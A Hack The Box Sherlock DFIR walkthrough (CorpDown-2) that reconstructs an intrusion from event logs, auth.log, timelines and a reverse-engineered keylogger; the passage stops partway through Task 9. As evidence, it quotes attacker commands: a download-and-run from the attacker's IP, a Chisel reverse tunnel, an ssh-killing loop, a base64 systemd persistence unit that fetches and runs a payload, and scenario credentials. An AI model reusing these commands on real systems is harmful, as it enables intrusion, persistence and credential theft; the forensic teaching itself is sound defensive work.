# 🏢 CorpDown-2 — HTB Sherlock DFIR Write-Up

*A task-by-task DFIR walkthrough: from a poisoned shortcut in an internal chat to a domain-admin backdoor, an RDP foothold and a WinSCP exfiltration — using Event Logs, wtmp, the USN journal, registry hives and one reverse-engineered keylogger.*

📖 Also on Medium: [CorpDown-2 HTB Sherlock Write-Up: From a Chat Shortcut to Domain Admin](https://medium.com/@Plo2wist/corpdown-2-htb-sherlock-write-up-from-a-chat-shortcut-to-domain-admin-1249126fad1b)

Every task below has the same structure, so you can reuse it as a mini-playbook:

| Block | What it gives you |
|---|---|
| **Answer** | the flag / value accepted by the platform |
| **Where to look** | the host and artifact that holds the evidence |
| **How I found it** | the steps, with a screenshot from the evidence (all images are in [`screenshots/`](screenshots/)) |
| **Concept** | why the artifact exists and what it proves |
| **Reproduce it** | the commands or tool clicks to repeat it on a Windows 10 FLARE VM |
| **Pattern** | what to recognise next time |

> **Platform:** Hack The Box — Sherlocks (DFIR) · **Difficulty:** Hard · **Tasks:** 20
> **Category:** Windows + Linux forensics · Lateral movement · Malware triage
> **Evidence:** Velociraptor/KAPE collections from a workstation (WKS01), a file server (FS01) and a domain controller (DC01), plus a catscale triage of a Linux server (app01)
> **Tools used:** Event Viewer, DB Browser for SQLite, MFTECmd, Registry Explorer, Timeline Explorer, Excel, CyberChef, Detect It Easy, FLOSS, IDA, Python
> **All timestamps in this article are UTC unless stated otherwise.**

---

## Table of contents

- [1. The scenario](#1-the-scenario)
- [2. Final answers (TL;DR)](#2-final-answers-tldr)
- [3. Read this first — the timezone trap](#3-read-this-first--the-timezone-trap)
- [4. Evidence overview and host map](#4-evidence-overview-and-host-map)
- [5. Attack timeline at a glance](#5-attack-timeline-at-a-glance)
- [6. Task 1 — Which file was downloaded from the internal chat?](#6-task-1--which-file-was-downloaded-from-the-internal-chat)
- [7. Task 2 — Which URL delivered the keylogger?](#7-task-2--which-url-delivered-the-keylogger)
- [8. Task 3 — Which command created the port-forwarding tunnel?](#8-task-3--which-command-created-the-port-forwarding-tunnel)
- [9. Task 4 — When was the SSH process terminated?](#9-task-4--when-was-the-ssh-process-terminated)
- [10. Task 5 — What is the keylogger's send interval?](#10-task-5--what-is-the-keyloggers-send-interval)
- [11. Task 6 — Where does the keylogger send its data?](#11-task-6--where-does-the-keylogger-send-its-data)
- [12. Task 7 — When did the attacker authenticate to app01?](#12-task-7--when-did-the-attacker-authenticate-to-app01)
- [13. Task 8 — When was the second executable downloaded?](#13-task-8--when-was-the-second-executable-downloaded)
- [14. Task 9 — What command gives persistence on app01?](#14-task-9--what-command-gives-persistence-on-app01)
- [15. Task 10 — How long did the attacker stay on app01?](#15-task-10--how-long-did-the-attacker-stay-on-app01)
- [16. Task 11 — Which alternative account reached DC01?](#16-task-11--which-alternative-account-reached-dc01)
- [17. Task 12 — How was the malicious executable started?](#17-task-12--how-was-the-malicious-executable-started)
- [18. Task 13 — Which service did the attacker create?](#18-task-13--which-service-did-the-attacker-create)
- [19. Task 14 — When was Defender real-time protection disabled?](#19-task-14--when-was-defender-real-time-protection-disabled)
- [20. Task 15 — Which account was added to Domain Admins?](#20-task-15--which-account-was-added-to-domain-admins)
- [21. Task 16 — When was RDP enabled?](#21-task-16--when-was-rdp-enabled)
- [22. Task 17 — When did the backdoor account log in over RDP?](#22-task-17--when-did-the-backdoor-account-log-in-over-rdp)
- [23. Task 18 — Which application did the attacker abuse?](#23-task-18--which-application-did-the-attacker-abuse)
- [24. Task 19 — What file was staged for exfiltration?](#24-task-19--what-file-was-staged-for-exfiltration)
- [25. Task 20 — Which credentials authenticated to the exfiltration server?](#25-task-20--which-credentials-authenticated-to-the-exfiltration-server)
- [26. Indicators of compromise](#26-indicators-of-compromise)
- [27. MITRE ATT&CK mapping](#27-mitre-attck-mapping)
- [28. Detection and hardening takeaways](#28-detection-and-hardening-takeaways)
- [29. Mistakes worth learning from](#29-mistakes-worth-learning-from)
- [30. Conclusion and references](#30-conclusion-and-references)

---

## 1. The scenario

> A security breach was detected on TriDsk-WKS01 shortly after an employee returned from vacation. The TriDsk corporate IR team identified additional anomalous activity but prematurely initiated containment and eradication before completing identification, analysis, and scoping, limiting situational awareness. The threat actor observed IR interference and adapted their operations, accelerating lateral movement across the corporate network and leveraging existing persistence. This facilitated backup deletion and large-scale data exfiltration, culminating in a Corp Down scenario that rendered standard restoration procedures ineffective.

Three phrases shape the investigation:

- **"Premature containment."** The responders acted before scoping, so the attacker had already seeded persistence on several machines. We must find all of them, not just the first.
- **"Leveraging existing persistence."** The attacker returned through footholds that survived the clean-up, which is why a Linux server, a file server and a domain controller all appear.
- **"Rendered standard restoration ineffective."** The end state is domain-admin control plus data theft. The evidence is spread across four hosts, so the job is to **stitch several independent artifacts into one timeline**.

---

## 2. Final answers (TL;DR)

- **Task 1:** `C:\Users\Martha\Downloads\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`
- **Task 2:** `http://93.121.68.219:8908/645.exe`
- **Task 3:** `powershell -Command C:\Users\martha\AppData\Local\Temp\svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22`
- **Task 4:** `2025-12-26 00:52:51`
- **Task 5:** `1200000`
- **Task 6:** `https://discord.com/api/webhooks/1452445434894221455/<TOKEN REDACTED>`
- **Task 7:** `2025-12-26 01:33:03`
- **Task 8:** `2025-12-26 01:50:20`
- **Task 9:** `curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd`
- **Task 10:** `230.42`
- **Task 11:** `FileSrv_Admin`
- **Task 12:** `powershell -c Start-Process C:\Users\Administrator\Music\update.exe`
- **Task 13:** `\\127.0.0.1\ADMIN$\f94c290.exe`
- **Task 14:** `2025-12-26 02:48:44`
- **Task 15:** `s1rx`
- **Task 16:** `2025-12-26 04:14:10`
- **Task 17:** `2025-12-26 04:23:02`
- **Task 18:** `WinSCP 6.5.3`
- **Task 19:** `C:\Users\Public\Downloads\Backup.7z`
- **Task 20:** `s1rx:S1rx_vzNDP79yv`

All 20 were accepted by the platform:

![Tasks 1 to 9 accepted](screenshots/00a-answers-accepted-tasks-1-9.png)

*Figure 0a — `00a-answers-accepted-tasks-1-9.png`: Tasks 1 to 9, each marked correct.*

![Tasks 9 to 17 accepted](screenshots/00b-answers-accepted-tasks-9-17.png)

*Figure 0b — `00b-answers-accepted-tasks-9-17.png`: Tasks 9 to 17, each marked correct.*

![Tasks 17 to 20 accepted](screenshots/00c-answers-accepted-tasks-17-20.png)

*Figure 0c — `00c-answers-accepted-tasks-17-20.png`: Tasks 17 to 20, each marked correct.*

The rest of this write-up explains **why** each answer is correct, **where** the artifact lives and **how** to reproduce it.

---

## 3. Read this first — the timezone trap

This room mixes **four different clocks**, and the platform expects UTC. Most wrong answers on this Sherlock come from here.

- **Windows event logs store UTC.** Event Viewer, however, **displays them in your machine's local time**. My Event Viewer screenshots on the host PC show **IST (UTC+5:30)**, so `06:27:44` on screen is `00:57:44` UTC. The Event Viewer inside my FLARE VM was set to **US Pacific (UTC−8)**, so `25-12-2025 20:14:10` on screen is `2025-12-26 04:14:10` UTC.
- **The reliable fix:** open the event's **Details tab, XML View**. `SystemTime` is always UTC and ends in `Z` (Figure 31 shows this).
- **The Linux server (app01) logs in local time, UTC+2.** The catscale `date` file says `08:01:18 UTC` while the archive name says `1001` (10:01 local), and the timeline CSV carries `+0200` on every row. So `Dec 26 03:33:03` in `auth.log` is `01:33:03` UTC.
- **Registry Explorer and MFTECmd show UTC.**

Rule of thumb: **convert every timestamp to UTC before you compare two artifacts, and write the offset next to it in your notes.**

---

## 4. Evidence overview and host map

The download unpacks into four folders plus a catscale archive:

![Evidence folders](screenshots/01-evidence-folders.png)

*Figure 1 — `01-evidence-folders.png`: the catscale archive and its extracted folder, plus one Velociraptor collection each for FS01, DC01 and TriDsk-WKS01.*

- **Host map.** WKS01 is the workstation (`10.101.2.7`). app01 is a Linux server (`10.101.1.12`). DC01 is the domain controller (`10.101.1.5`). FS01 is the file server (`10.101.1.10`). The attacker's server is `93.121.68.219`.
- **Velociraptor collections** (`TriDsk-WKS01-C…`, `FS01-C…`, `DC01-C…`). Each has `uploads\auto\C%3A\…`, a mirror of the endpoint's `C:` drive containing event logs, registry hives, Prefetch and user profiles, plus `uploads\ntfs\…` holding `$MFT` and `$UsnJrnl:$J`. The `%` sequences are URL-encoding (`%3A` is `:`), so a log called `Microsoft-Windows-Windows Defender%4Operational.evtx` is stored as `…%254Operational.evtx`.
- **catscale** is a Linux triage collector. It saves `/var/log`, shell histories, cron and systemd listings, a full filesystem timeline CSV and a `last` dump.

![catscale var log](screenshots/02-evidence-catscale-var-log.png)

*Figure 2 — `02-evidence-catscale-var-log.png`: the extracted `/var/log` of app01. `auth.log` and `wtmp` are the key files.*

**Safety:** one task needs the attacker's keylogger. I analysed it statically in a snapshotted FLARE VM with the network disabled and never ran it.

---

## 5. Attack timeline at a glance

All times UTC, rebuilt from the artifacts in the task sections.

- **00:42–00:43** — Martha downloads a `.pdf.lnk` from the internal chat service (Task 1).
- **00:52:47** — a PowerShell loop starts killing `ssh` (Task 4). **00:52:51** — her SSH session drops.
- **00:57:43** — `645.exe` is downloaded as `temp.exe`, the keylogger (Task 2). **00:58:43** — Defender flags it. **01:00:40** — it runs.
- **01:24–01:26** — Chisel is downloaded as `svchosts.exe`, flagged and re-downloaded. **01:31:09** — the tunnel is opened (Task 3).
- **01:33:03** — attacker SSHes to app01 as `dev01@tridsk.local` (Task 7).
- **01:36 and 01:50:20** — two executables downloaded on app01 (Task 8). A systemd service gives persistence (Task 9).
- **02:16:05 and 02:21:55** — a payload is downloaded twice on DC01 from `93.121.68.219:1290`. **02:22:51** — `update.exe` runs (Task 12). `FileSrv_Admin` logs on to DC01 from app01 during this phase (Task 11).
- **02:46–02:48:44** — Defender behaviour monitoring, then real-time protection, disabled (Task 14).
- **03:33:44** — service `f94c290` created (Task 13). **03:43:16** — user `s1rx` created, **03:43:55** added to Domain Admins (Task 15).
- **03:16** — `PsExec.exe` downloaded on DC01. **03:27–03:32** — `del.exe` downloaded and launched several times (the deletion stage; not analysed because no task asks about it).
- **03:45–03:48** — RDP enable attempt fails on DC01.
- **04:14:10** — RDP enabled on FS01 (Task 16). **04:23:02** — backdoor RDP login (Task 17).
- **04:37:57** — WinSCP installed (Task 18). **04:45:30** — `Backup.7z` built, **04:46:07** moved to `Public\Downloads` (Task 19). **04:47:59** — WinSCP session to the attacker's server saved (Task 20). **04:49:53** — archive deleted.
- **07:23:28** — the attacker's last session on app01 ends (Task 10).

---

## 6. Task 1 — Which file was downloaded from the internal chat?

**Question:** The attacker abused an internal communication service and shared a malicious file. What is the full path of the downloaded file?
**Answer:** `C:\Users\Martha\Downloads\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`

### Where to look

Martha's Microsoft Edge profile in the WKS01 collection, specifically the browser's **`History`** SQLite database. Chromium-based browsers keep every download in a `downloads` table.

### How I found it

I copied `History` to my desktop (Edge keeps it locked while running), opened it in **DB Browser for SQLite** and browsed the `downloads` table. Two rows appear. Row 2 has `target_path = C:\Users\martha\Downloads\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`.

![Edge downloads table](screenshots/03-task01-edge-history-downloads-table.png)

*Figure 3 — `03-task01-edge-history-downloads-table.png`: the `downloads` table in DB Browser. The `target_path` column holds the full path.*

The companion table `downloads_url_chains` records where the file came from: `http://app01/uploads/…`, with the referrer `http://app01/chat`. So the "internal communication service" is a chat application hosted on app01, the same Linux server that appears again in Tasks 7 to 10.

### The concept: double extensions and `.lnk` files

A `.lnk` is a Windows **shortcut**. It can run a command when double-clicked, but Explorer hides the `.lnk` extension, so `ReleaseNotes_v1.pdf.lnk` appears as `ReleaseNotes_v1.pdf`. Attackers use a **double extension** to make a shortcut look like a document. The lure here is a plausible company file (monthly release notes) delivered from a *trusted internal chat*, which defeats the usual "don't open attachments from outside" training.

### Reproduce it

Browser history is a database, so any SQLite tool works. In a terminal:

```
sqlite3 History "select target_path, tab_url, referrer from downloads;"
```

**Pattern to remember:** to answer "what did this user download", check the browser's `downloads` and `downloads_url_chains` tables first. They give the path, the source URL and the referrer in one place.

---

## 7. Task 2 — Which URL delivered the keylogger?

**Question:** The attacker downloaded a keylogger. What exact URL was used?
**Answer:** `http://93.121.68.219:8908/645.exe`

### Where to look

`Windows\System32\winevt\Logs\Windows PowerShell.evtx` — the **classic** PowerShell log, not the newer `Microsoft-Windows-PowerShell%4Operational.evtx`.

### How I found it

The classic log has few events (289 here). Opening it in Event Viewer, **Event 403 and Event 400** both contain a `HostApplication=` field holding the full command line that started the PowerShell host:

```
powershell -Command powershell.exe 'iwr "http://93.121.68.219:8908/645.exe" -OutFile "C:\Users\Public\Music\temp.exe"'
```

![Event 403 with the iwr command](screenshots/04-task02-event403-iwr-keylogger-url.png)

*Figure 4 — `04-task02-event403-iwr-keylogger-url.png`: `HostApplication` shows `iwr` (Invoke-WebRequest) fetching `645.exe` and saving it as `temp.exe` in `C:\Users\Public\Music`.*

![Event list around the download](screenshots/05-task02-event-list-0627.png)

*Figure 5 — `05-task02-event-list-0627.png`: the cluster of events at 06:27:43 on screen. With the IST offset, that is `00:57:43` UTC (see Section 3).*

![Event 400 detail](screenshots/06-task02-event400-detail.png)

*Figure 6 — `06-task02-event400-detail.png`: the matching Event 400 (engine started) for the same command.*

### Corroboration from other artifacts

- **USN journal / MFT:** `temp.exe` is created at `00:57:44`, one second after the command.
- **Defender:** the detection log `ProgramData\Microsoft\Windows Defender\Support\MPDetection-20251226-003654.log` records `DETECTION Trojan:Win32/Bearfoos.B!ml file:C:\Users\Public\Music\temp.exe` at `00:58:43`.
- **Prefetch:** `TEMP.EXE-8128BF2B.pf` shows it ran at about `01:00:40`.
- **Velociraptor `uploads.csv`:** lists the file with SHA-256 `863e73be9fa1e6ece85edaeb76d76746bd7c44b4763c467cf9ffe02b84fc51c2` and size 52,224 bytes.

### The concept: why the classic PowerShell log matters

Event IDs 400 and 403 record the **start and stop of a PowerShell engine** and include the host application's command line. They exist even when the better-known **Script Block Logging (Event 4104)** is switched off, which is the default. Analysts often skip this log and miss commands run as `powershell -Command …`.

### Reproduce it

```powershell
Get-WinEvent -Path ".\Windows PowerShell.evtx" |
  Where-Object { $_.Id -in 400,403 -and $_.Message -match 'HostApplication=.*http' } |
  Select-Object TimeCreated, @{n='Cmd';e={($_.Message -split "`n" | Select-String 'HostApplication').Line}}
```

`Get-WinEvent` reports `TimeCreated` in local time. Add `.ToUniversalTime()` before you compare it with another source.

**Pattern to remember:** search `HostApplication=` for `iwr`, `curl`, `DownloadString`, `-enc`, `http`. It finds one-liners that never touched disk as a script.

---

## 8. Task 3 — Which command created the port-forwarding tunnel?

**Question:** The attacker abused a protocol to pivot, using a tool for port forwarding. What is the full command line?
**Answer:** `powershell -Command C:\Users\martha\AppData\Local\Temp\svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22`

### Where to look

The same classic PowerShell log as Task 2, a little later in the timeline.

### How I found it

Scrolling forward from the keylogger events, **Event 400 at 01:31:09 UTC** (07:01:09 on my IST screen) has a very different command line:

![Event 400 with the Chisel command](screenshots/07-task03-event400-chisel-command.png)

*Figure 7 — `07-task03-event400-chisel-command.png`: `HostApplication` shows `svchosts.exe client --fingerprint … 93.121.68.219:8080 R:8000:10.101.1.12:22`.*

### Decoding the command

- **`svchosts.exe`** is not the real `svchost.exe`. It has an extra `s`. This is **masquerading** by near-identical name, and it sits in `AppData\Local\Temp`, where Windows never keeps `svchost`.
- **`client --fingerprint … 93.121.68.219:8080`** is the syntax of **Chisel**, an open-source TCP tunnel carried over HTTP and WebSocket. `client` connects out to the attacker's server on port 8080. `--fingerprint` pins the server's key so a defender cannot swap in a different server.
- **`R:8000:10.101.1.12:22`** is a **reverse remote forward**. The attacker's server opens port **8000**, and anything sent to it is delivered through the tunnel to **`10.101.1.12` port `22`** — SSH on the internal Linux server app01.

So the "protocol abused" for pivoting is **SSH**, and Chisel is the tool that makes an internal SSH port reachable from the internet. Because the tunnel is outbound-only, the firewall never sees an inbound connection.

### Supporting timeline

Chisel took three attempts. The tool was downloaded at `01:24:29`, Defender flagged it at `01:24:37` (it is a known tunnelling tool) and quarantined it, and the attacker re-downloaded it at about `01:25:55` and `01:26:58` before starting the tunnel at `01:31:09`.

### Reproduce it

Filter Event Viewer on Event IDs 400 and 403 and use **Find** for `fingerprint` or `R:`.

**Pattern to remember:** a binary named after a Windows process but running from a user's Temp folder, with `client`, `--fingerprint` or an `R:port:host:port` argument, is a Chisel reverse tunnel.

---

## 9. Task 4 — When was the SSH process terminated?

**Question:** To force the user to re-enter her credentials, the attacker deployed a script that kills the process of the abused protocol. What is the termination time?
**Answer:** `2025-12-26 00:52:51`

### Where to look

Two hosts, which is the point of this task:

1. **WKS01**, classic PowerShell log: the script that does the killing.
2. **app01**, `auth.log` and `wtmp`: the moment the SSH connection actually dropped.

### The script (WKS01, 00:52:47 UTC)

An Event 400 contains an `Invoke-ProcessKiller` function ending in:

```
while($true){ Start-Sleep $Sleep; Get-Process $ProcessName | % { Stop-Process $_.Id -Force } }
Invoke-ProcessKiller -ProcessName "ssh" -Sleep "1"
```

Every second it looks for a process called `ssh` and kills it. Martha cannot keep an SSH session open, so she retypes her password again and again, and the keylogger from Task 2 records every attempt. This is **credential harvesting by denial of service**.

### The kill time (app01)

WKS01 had process auditing off, so there is no `4689` (process exit) event to read. The other end of the connection has the evidence instead. Her SSH session to app01 was `dev01@tridsk.local`, session 47, opened at `02:48:03` local. In `auth.log`:

```
Dec 26 02:52:51 app01 sshd[34167]: pam_unix(sshd:session): session closed for user dev01@tridsk.local
Dec 26 02:52:51 app01 systemd-logind[1073]: Session 47 logged out.
```

`02:52:51` local (UTC+2) is **`00:52:51` UTC**, which is four seconds after the killer started. The `last` output agrees: `dev01@TriDsk.local pts/0 … Fri Dec 26 02:48:05 … 02:52:51 (00:04) 10.101.2.7`.

![last wtmp output](screenshots/08-task04-last-wtmp-dev01-pts0.png)

*Figure 8 — `08-task04-last-wtmp-dev01-pts0.png`: the `pts/0` session from `10.101.2.7` (WKS01) lasting four minutes and ending at 02:52:51 local.*

![auth.log session closed](screenshots/09-task04-authlog-session-closed-0252.png)

*Figure 9 — `09-task04-authlog-session-closed-0252.png`: `auth.log` records the session closing and being removed at 02:52:51.*

### The concept: use both ends of a connection

When a client process dies, the server logs the disconnect at the same instant. If the local host has no process-exit logging, **the remote host's logs fill the gap**. The caveat belongs in the report: this time is an inference from the server side, not a direct WKS01 artifact.

### Reproduce it

```
last -f wtmp
grep "Dec 26 02:5" auth.log
```

**Pattern to remember:** a tight `Start-Sleep` + `Get-Process` + `Stop-Process` loop is a "process killer". Check what it targets, and ask what the user would do next.

---

## 10. Task 5 — What is the keylogger's send interval?

**Question:** What interval (in milliseconds) does the keylogger wait before sending captured data?
**Answer:** `1200000` (20 minutes)

### Where to look

The keylogger itself: **`C:\Users\Public\Music\temp.exe`** in the WKS01 collection (`uploads\auto\C%3A\Users\Public\Music\`).

![temp.exe on disk](screenshots/10-task05-temp-exe-location.png)

*Figure 10 — `10-task05-temp-exe-location.png`: the sample in the collection, next to `desktop.ini`.*

**Getting the file:** Defender flags this sample (`Trojan:Win32/Bearfoos.B!ml`) and may delete it as you extract the evidence. Exclude the evidence folder first, then confirm the SHA-256 is `863e73be9fa1e6ece85edaeb76d76746bd7c44b4763c467cf9ffe02b84fc51c2` (`Get-FileHash`).

### Step 1 — what kind of file is it?

**Detect It Easy** reports a 64-bit console PE, 51 KiB, built with **Microsoft Visual C++ (Visual Studio 2022)**, compile timestamp **2025-12-25 14:39:14**.

![DIE output](screenshots/11-task05-die-temp-exe.png)

*Figure 11 — `11-task05-die-temp-exe.png`: native C++, not .NET. That decides the toolkit (IDA or Ghidra, not dnSpy).*

### Step 2 — find where it sleeps

In IDA, the **Imports** tab shows `KERNEL32 → Sleep`. Double-clicking the entry in the *Imports window* leads to `Sleep` in the `.idata` segment, and **X** lists every caller.

![IDA imports](screenshots/12-task05-ida-sleep-import.png)

*Figure 12 — `12-task05-ida-sleep-import.png`: `Sleep` at `0x140009000`.*

![IDA xrefs to Sleep](screenshots/13-task05-ida-xrefs-to-sleep.png)

*Figure 13 — `13-task05-ida-xrefs-to-sleep.png`: five calls to `Sleep`, all in `main`.*

None of the five is the 20-minute delay. The first one (`main+44B`) shows the keylogger's **polling loop**:

![Polling loop](screenshots/14-task05-ida-key-polling-loop.png)

*Figure 14 — `14-task05-ida-key-polling-loop.png`: `Sleep(0x32)` (50 ms), a counter that stops after 255, and `GetAsyncKeyState` with `vKey` in `ecx`.*

### Step 3 — the real interval

The decompiled `main` shows that the sleeps are all short (`0x32`, `0xC8`, `0xA`). The 20-minute value is not a sleep at all. It is a **timer comparison**:

```c
if ( clock() - v63 >= 1200000 )
{
  sub_1400023D0();      // send the buffered data
  v63 = clock();        // restart the timer
}
Sleep(0xAu);
```

![clock() >= 1200000](screenshots/15-task05-ida-clock-1200000.png)

*Figure 15 — `15-task05-ida-clock-1200000.png`: line 522 of `main` (address `0x14000432F`) compares `clock() - v63` with `1200000`.*

On Windows, `clock()` returns **milliseconds**, so **1,200,000 ms = 20 minutes**. Every 20 minutes the program calls `sub_1400023D0` (the exfiltration routine) and resets `v63`.

### What `main` tells us about the keylogger

- `ShowWindow(GetConsoleWindow(), 0)` hides the console.
- `GetForegroundWindow` plus `GetWindowTextA` log the active window title as `[Window: …]`, so each keystroke has context.
- `for (i = 8; i <= 255; ++i) GetAsyncKeyState(i)` polls every key and tests `== -32767` to catch a fresh key press.
- Mouse buttons 1, 2 and 4 are logged as `[LEFT CLICK]`, `[RIGHT CLICK]` and `[MIDDLE CLICK]`.

### The concept: batching and where the number lives

Keyloggers **buffer** keystrokes and send them in batches. Many send on a `Sleep(n)` loop, but this one compares elapsed `clock()` ticks to a threshold. That is why searching `Sleep` for the value fails: always look for the constant itself (`1200000` is `0x124F80`).

### Reproduce it

In IDA press **Alt+I** (immediate value) and enter `1200000`. In Ghidra use **Search → For Scalars**. IDA also shows the line number and address in the status bar (`main:522 (14000432F)`).

**Pattern to remember:** `GetAsyncKeyState` in a 8–255 loop means a keylogger; the send interval is a constant near an exfiltration call, and the comparison may use `clock()`, `GetTickCount()` or `GetTickCount64()` instead of `Sleep`.

---

## 11. Task 6 — Where does the keylogger send its data?

**Question:** The keylogger exfiltrated data to a remote server. What is the full destination URL?
**Answer:** `https://discord.com/api/webhooks/1452445434894221455/<TOKEN REDACTED>`

### Step 1 — strings

I ran **FLOSS**, which extracts plain, stack-built and decoded strings:

```
floss.exe temp.exe > floss.txt
findstr /i "discord webhook http" floss.txt
```

There is **no `discord` string** in the file. What appears instead is a list of **WinHTTP API names** (`WinHttpOpen`, `WinHttpConnect`, `WinHttpSendRequest`, `WinHttpReadData`, …) and one URL: `https://pastebin.com/raw/vt8yt1pH`.

![FLOSS output](screenshots/16-task06-floss-pastebin-string.png)

*Figure 16 — `16-task06-floss-pastebin-string.png`: WinHTTP imports and the Pastebin URL. No Discord URL is stored in the binary.*

### Step 2 — read the paste

Opening the Pastebin address in a browser **on the host** (never from the malware VM) shows a single line of text, the Discord webhook URL:

![Pastebin webhook](screenshots/17-task06-pastebin-webhook.png)

*Figure 17 — `17-task06-pastebin-webhook.png`: the paste holds the webhook. The token has been blurred in the published version.*

### The concept: a dead-drop resolver

The malware does not hard-code its destination. At run time it fetches a small text page and uses its content as the exfiltration endpoint. This is called a **dead-drop resolver**. It gives the operator two benefits: they can change the destination without recompiling, and the sample contains no obvious Discord indicator for string-based detection. A **Discord webhook** is a URL that accepts HTTP `POST` messages with no login, which makes it a free, TLS-encrypted exfiltration channel that blends into normal traffic.

### A sanity check on the ID

A webhook ID is a Discord **snowflake**. Shifting it right by 22 bits and adding the Discord epoch (1420070400000 ms) gives the creation time. `1452445434894221455` decodes to **2025-12-21 23:39:36 UTC**, a few days before the intrusion, which fits a webhook made for this operation.

### Reproduce it

```
python -c "i=1452445434894221455; import datetime; print(datetime.datetime.fromtimestamp(((i>>22)+1420070400000)/1000, datetime.timezone.utc))"
```

**Pattern to remember:** WinHTTP or WinINet imports plus a paste-site URL (Pastebin, Gist, a raw GitHub file) and no visible C2 string means a dead-drop resolver. Fetch the page and check the content, and treat a Discord webhook as a live credential: **never post to it**.

---

## 12. Task 7 — When did the attacker authenticate to app01?

**Question:** After harvesting credentials, the attacker moved laterally. When did they successfully authenticate to the new endpoint?
**Answer:** `2025-12-26 01:33:03`

### Where to look

app01: `catscale_out\Logs\…var-log.tar.gz` → `var\log\auth.log`.

### How I found it

Two minutes after the Chisel tunnel started (01:31:09 UTC), `auth.log` shows:

```
Dec 26 03:33:03 app01 sshd[35151]: pam_unix(sshd:auth): authentication failure; rhost=10.101.2.7 user=dev01@tridsk.local
Dec 26 03:33:03 app01 sshd[35151]: pam_sss(sshd:auth): authentication success; rhost=10.101.2.7 user=dev01@tridsk.local
Dec 26 03:33:03 app01 sshd[35151]: Accepted password for dev01@tridsk.local from 10.101.2.7 …
Dec 26 03:33:03 app01 sshd[35151]: pam_unix(sshd:session): session opened for user dev01@tridsk.local
Dec 26 03:33:03 app01 systemd-logind[1073]: New session 55 of user dev01@tridsk.local.
```

![Accepted password in auth.log](screenshots/19-task07-authlog-accepted-0333.png)

*Figure 19 — `19-task07-authlog-accepted-0333.png`: the failure, the SSSD success and the `Accepted password` line, all at 03:33:03 local.*

`03:33:03` local (UTC+2) is **`01:33:03` UTC**.

### Reading the log

- **The "authentication failure" line is normal here.** The server is joined to Active Directory. `pam_unix` checks the *local* password file first and fails because `dev01@tridsk.local` is a **domain** account, then `pam_sss` (SSSD) validates it against AD and succeeds. The line that matters is `Accepted password`.
- **The source IP is `10.101.2.7`, the workstation**, not the attacker's server. This is the Chisel tunnel at work: the attacker connects to port 8000 on their own server, and the tunnel client on WKS01 opens the connection to app01, so app01 sees WKS01.
- The password worked because the keylogger from Task 5 captured it.

### Reproduce it

```
grep -E "Accepted|session opened" auth.log | grep "Dec 26"
```

**Pattern to remember:** the first `Accepted` for a user from an unusual source, minutes after a tunnel appears, marks the pivot. Remember to convert the server's local time.

---

## 13. Task 8 — When was the second executable downloaded?

**Question:** On the second system, the attacker downloaded two malicious executables. When was the second one downloaded?
**Answer:** `2025-12-26 01:50:20`

### Where to look

Two artifacts that confirm each other:

1. **`dev01`'s `.bash_history`**: shows *what* was downloaded.
2. **`Misc\app01-20251226-1001-full-timeline.csv`**: shows *when* (the timeline lists four timestamps per file).

### How I found it

The history shows two `wget` downloads into `/tmp`: first `b22` saved as `/tmp/bash`, then `b21` saved as `/tmp/sh`. Both file names imitate system binaries. The timeline (opened in Excel) lists each file's access, modification, change and **creation (birth)** times:

![Timeline CSV in Excel](screenshots/20-task08-timeline-csv-excel.png)

*Figure 20 — `20-task08-timeline-csv-excel.png`: the full filesystem timeline. Every row carries a `+0200` offset.*

![/tmp/sh birth time](screenshots/21-task08-tmp-sh-birth-time.png)

*Figure 21 — `21-task08-tmp-sh-birth-time.png`: `/tmp/sh` with its birth time `2025-12-26 03:50:20.879 +0200`, which is `01:50:20` UTC. The first file, `/tmp/bash`, was created at `03:36:03 +0200` (`01:36:03` UTC).*

### The concept: which of the four timestamps?

- **Modified (mtime)** changes when content changes.
- **Changed (ctime)** changes when metadata changes (permissions, rename).
- **Accessed (atime)** changes when the file is read or run.
- **Birth (crtime)** is set **once, when the file is created**. A download creates the file, so birth time is the download time. After `chmod +x` and execution, the other three move on, which is why they show later times in the same row.

### Reproduce it

```
grep -E "/tmp/(sh|bash)," app01-20251226-1001-full-timeline.csv
```

**Pattern to remember:** for "when was it downloaded", use the file's **creation time**, not modified time, and always check which column is which.

---

## 14. Task 9 — What command gives persistence on app01?

**Question:** The attacker established persistence on the second endpoint after escalating privileges. What full command runs as part of the persistence mechanism?
**Answer:** `curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd`

### Where to look

catscale's persistence collection, which lists **systemd unit files**. A cron check came up empty, so systemd was the next place.

### How I found it

Among the normal units (`thermald`, `ssh`) sits an odd one named **"System Journal Helper Service"**:

```
[Unit]
Description=System Journal Helper Service
After=network.target
[Service]
Type=simple
ExecStart=/bin/bash -c "echo 'Y3VybCAtZnNTTCBodHRwOi8vOTMuMTIxLjY4LjIxOTo4OTA4L3VwZGF0MyAtbyAvZGV2L3NobS8udXBkJiYgY2htb2QgK3ggL2Rldi9zaG0vLnVwZCYmIC9kZXYvc2htLy51cGQ=' | base64 -d | bash"
Restart=always
RestartSec=60
StandardOutput=null
StandardError=null
```

![The rogue systemd unit](screenshots/22-task09-systemd-unit-base64.png)

*Figure 22 — `22-task09-systemd-unit-base64.png`: the unit sits between two legitimate ones. The base64 blob in `ExecStart` is boxed.*

Decoding the blob in CyberChef (**From Base64**) gives the answer:

![CyberChef decode](screenshots/23-task09-cyberchef-decoded.png)

*Figure 23 — `23-task09-cyberchef-decoded.png`: From Base64 turns the blob into `curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd`.*

### What the unit does

- **`Restart=always` with `RestartSec=60`** means the service re-runs every minute if it ever stops.
- **`/dev/shm`** is RAM-backed. A file there leaves no trace on disk and vanishes at reboot, but the service downloads it again.
- **`.upd`** has a leading dot, so `ls` hides it.
- **Silenced output** (`StandardOutput=null`) hides errors.
